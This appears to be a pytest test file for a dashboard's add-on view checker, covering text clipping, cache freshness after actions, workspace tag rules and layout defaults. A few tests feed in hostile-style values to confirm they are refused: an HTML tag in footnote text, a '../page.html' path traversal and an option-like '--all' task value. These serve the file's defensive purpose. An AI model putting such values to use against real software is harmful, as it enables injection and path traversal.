    css = (WEBDIR / "pages" / "tickets.css").read_text()
    # ORCH-576: the board is status rows (kit widgets.css); on the phone each row is one column of tiles, no swiping
    assert ".kanban-col" not in css
    kit = (KITDIR / "widgets.css").read_text()
    assert ".status-row{grid-template-columns:1fr" in kit and ".tile-grid{grid-template-columns:1fr}" in kit
    # Reduced motion for Home comes from the kit (motion.css switches every animation and transition off).
    assert 'href="kit/motion.css"' in (WEBDIR / "index.html").read_text()


def test_a_view_that_needs_a_few_seconds_is_not_stale(ws, fake_orch):
    """fb20: the old 2 s limit turned a slow but working add-on view (Focus with live sessions) into "Not up to
    date" and hid new sessions; the default limit leaves room for it."""
    from orch_dashboard import views

    assert views.TIMEOUT >= 10.0


def test_a_refused_change_from_an_old_page_tells_the_person_to_reload():
    js = webjs.all_js()
    err = js[js.index("function changeError") :]
    err = err[: err.index("const finishedAt")]
    assert (
        "This ticket changed since you opened it. Look at it again, then accept." in err
        and "Read it again" in err
    )


@pytest.mark.parametrize("length", [200, 201, 300])
def test_long_footnote_keeps_the_view(length):
    v = example()
    v["blocks"].append({"type": "footnote", "text": "x" * length})
    out = check_view(v)
    assert out is not None
    assert len(out["blocks"]) == len(v["blocks"])
    assert out["blocks"][-1]["text"] == ("x" * 199 + "…" if length > 200 else "x" * length)
    assert v["blocks"][-1]["text"] == "x" * length
    VALIDATOR.validate(out)


@pytest.mark.parametrize(
    "mutate",
    [
        lambda v: v.update(notice="x" * 300, button={**BUTTON, "label": "x" * 100}),
        lambda v: v["blocks"][0].update(label="x" * 300, value="x" * 300),
        lambda v: v["blocks"][3]["days"][0]["items"][0].update(title="x" * 300),
        lambda v: v["blocks"][4]["items"][0].update(title="x" * 300, subtitle="x" * 300),
        lambda v: v["blocks"][6]["rows"][0]["cells"].update(took="x" * 300),
    ],
)
def test_other_views_clip_display_text_without_losing_blocks(mutate):
    original = example()
    mutate(original)
    before = copy.deepcopy(original)
    out = check_view(original)
    assert out is not None
    assert len(out["blocks"]) == len(original["blocks"])
    VALIDATOR.validate(out)
    assert original == before
    assert check_view(out) == out


@pytest.mark.parametrize("text", ["x" * 300 + "<b>", "", 300, None])
def test_footnote_still_refuses_non_plain_text(text):
    v = example()
    v["blocks"].append({"type": "footnote", "text": text})
    assert check_view(v) is None


def test_long_action_argument_is_never_clipped():
    v = example()
    v["blocks"] = [
        {
            "type": "settings",
            "title": "Settings",
            "rows": [
                {
                    "label": "Setting",
                    "value": "Value",
                    "button": {
                        "label": "Change",
                        "action": {"op": "addon.act", "args": {"id": "x" * 300}},
                    },
                }
            ],
        }
    ]
    assert check_view(v) is None


def test_long_accordion_text_keeps_the_row_and_actions():
    v = _acc_view()
    item = v["blocks"][0]["items"][0]
    item["toggle"]["text"] = "x" * 300
    item["detail"][1]["lines"] = ["x" * 300]
    out = check_view(v)
    assert out is not None
    row = out["blocks"][0]["items"][0]
    assert row["toggle"]["text"] == "x" * 23 + "…"
    assert row["detail"][1]["lines"] == ["x" * 199 + "…"]
    assert row["actions"] == item["actions"]
    VALIDATOR.validate(out)


def test_paged_views_kept_are_limited(tmp_path):
    """ORCH-3614: asking for many page numbers never grows the held views without limit."""
    from orch_dashboard import views

    p = views.ViewPuller(tmp_path, "orch")
    view = {"schema": "orch.addon-view/1", "generated_at": "2026-12-10T00:00:00Z", "blocks": []}
    p._run = lambda name, page=1: (view, "")
    for k in range(2, 2 + views.MAX_PAGED_KEPT + 20):
        p.pull("lessons", k)
    assert len([k for k in p.last if "?page=" in k]) == views.MAX_PAGED_KEPT


def test_a_pull_begun_before_an_action_is_not_served_after_it(tmp_path):
    """ORCH-4082: a view pull that began before an action (Pin) ended after it and was kept as fresh, and a reload
    that joined it got the old state: the release CI run saw the file unpinned after Pin and a reload."""
    import threading

    from orch_dashboard import views

    p = views.ViewPuller(tmp_path, "orch")
    state = {"pinned": False}
    started, release = threading.Event(), threading.Event()

    def run(name, page=1):
        seen = state["pinned"]  # the add-on reads its state at the start of the command
        started.set()
        release.wait(5)
        return {
            "schema": "orch.addon-view/1",
            "generated_at": "2026-12-13T00:00:00Z",
            "blocks": [],
            "x": seen,
        }, ""

    p._run = run
    early = threading.Thread(target=p.pull, args=("publish",))
    early.start()  # the page's own pull, before the action
    assert started.wait(5)
    state["pinned"] = True  # the action changes the state ...
    p.forget()  # ... and forgets the views
    started.clear()
    out = {}
    late = threading.Thread(target=lambda: out.update(p.pull("publish")))
    late.start()  # the reload right after it
    time.sleep(0.1)
    release.set()
    early.join(5)
    late.join(5)
    assert out["state"] == "ok" and out["view"]["x"] is True
    assert p.pull("publish")["view"]["x"] is True  # and what is kept as fresh is the new state


def test_a_pull_that_ends_after_an_action_is_only_the_fallback(tmp_path):
    """ORCH-4082: a pull begun before an action keeps its view only as the fallback; the next open pulls again."""
    from orch_dashboard import views

    p = views.ViewPuller(tmp_path, "orch")
    runs = []
    view = {"schema": "orch.addon-view/1", "generated_at": "2026-12-13T00:00:00Z", "blocks": []}

    def run(name, page=1):
        runs.append(name)
        if len(runs) == 1:
            p.forget()  # an action lands while the first pull runs
        return view, ""

    p._run = run
    assert p.pull("publish")["state"] == "ok"
    assert p.last["publish"]["fetched"] == 0.0
    assert p.pull("publish")["state"] == "ok" and len(runs) == 2
    assert p.last["publish"]["fetched"] > 0


def _workspaces_view(tags, own_tags=None):
    card = {
        "id": "ws_bbbbbbbbbb",
        "name": "Bank",
        "online": True,
        "tags": tags,
        "messages": "both",
        "you": {"tasks": "ask", "work": "no"},
        "they": {"tasks": "ask", "work": "no"},
    }
    block = {"type": "workspaces", "items": [card]}
    if own_tags is not None:
        block["own"] = {"name": "Me", "tags": own_tags}
    return {**example(), "blocks": [block]}


@pytest.mark.parametrize("tag", ["sales", "month-end", "team2", "a-tag-of-24-characters-x"])
def test_a_workspace_tag_the_contract_allows_passes_both_checks(tag):
    """addon-view.schema.json and relay-api.md: a workspace tag is [a-z0-9-], 1 to 24 characters. A second
    pattern of the same name (list item tags, letters only, 12 long) used to replace it, so one peer with the
    tag "month-end" made the whole workspaces view fail."""
    v = _workspaces_view([tag], own_tags=[tag])
    assert not list(VALIDATOR.iter_errors(v))
    assert check_view(v) is not None


@pytest.mark.parametrize("tag", ["Sales", "a_b", "", "x" * 25])
def test_a_workspace_tag_outside_the_contract_fails_both_checks(tag):
    v = _workspaces_view([tag])
    assert list(VALIDATOR.iter_errors(v)) and check_view(v) is None


@pytest.mark.parametrize(
    "sample", sorted((CONTRACTS / "addon-view").glob("*kit*.json")), ids=lambda p: p.stem
)
def test_kit_samples_read_the_same_in_the_schema_and_the_page(sample):
    """ORCH-4744: headline, meter, board, own piece, columns."""
    v = json.loads(sample.read_text())
    good = sample.name.startswith("valid-")
    assert (not list(VALIDATOR.iter_errors(v))) is good
    got = check_view(v)
    assert (got is not None) is good
    if good:
        assert got == v  # nothing of it is dropped or cut


def test_an_unknown_look_is_the_default_and_bad_data_leaves_the_blocks():
    v = {
        **example(),
        "layout": "circle",
        "accent": "pink",
        "own_page": "page.html",
        "data": {"n": float("nan")},
    }
    got = check_view(v)
    assert got["blocks"] and not {"layout", "accent", "own_page", "data"} & set(got)
    assert "own_page" not in check_view({**v, "data": {"x": "y" * 70000}})
    assert "own_page" not in check_view({**v, "data": {}, "own_page": "../page.html"})
    assert check_view({**v, "data": {}})["own_page"] == "page.html"


def test_at_most_four_own_pieces():
    own = [{"type": "own", "file": f"p{i}.html"} for i in range(5)]
    assert check_view({**example(), "blocks": own[:4]}) and check_view({**example(), "blocks": own}) is None


def test_a_workspace_card_with_an_always_passes_the_view_check():  # ORCH-4462
    from orch_dashboard import views

    right = {"tasks": "always", "work": "ask"}
    card = {"id": "ws_abcdefghij", "name": "Finance", "online": True, "tags": [], "messages": "both"}
    card |= {"you": right, "they": right, "always": {"tasks": ["g_0123456789abcdef"]}}
    view = {"schema": "orch.addon-view/1", "generated_at": "2026-12-25T10:00:00Z"}
    ok = views.check_view(view | {"blocks": [{"type": "workspaces", "items": [card]}]})
    assert ok and ok["blocks"][0]["items"][0]["always"] == {"tasks": ["g_0123456789abcdef"]}
    for bad in ({"tasks": ["--all"]}, {"other": []}, ["g_0123456789abcdef"]):
        out = views.check_view(view | {"blocks": [{"type": "workspaces", "items": [card | {"always": bad}]}]})
        assert not (out or {}).get("blocks"), bad
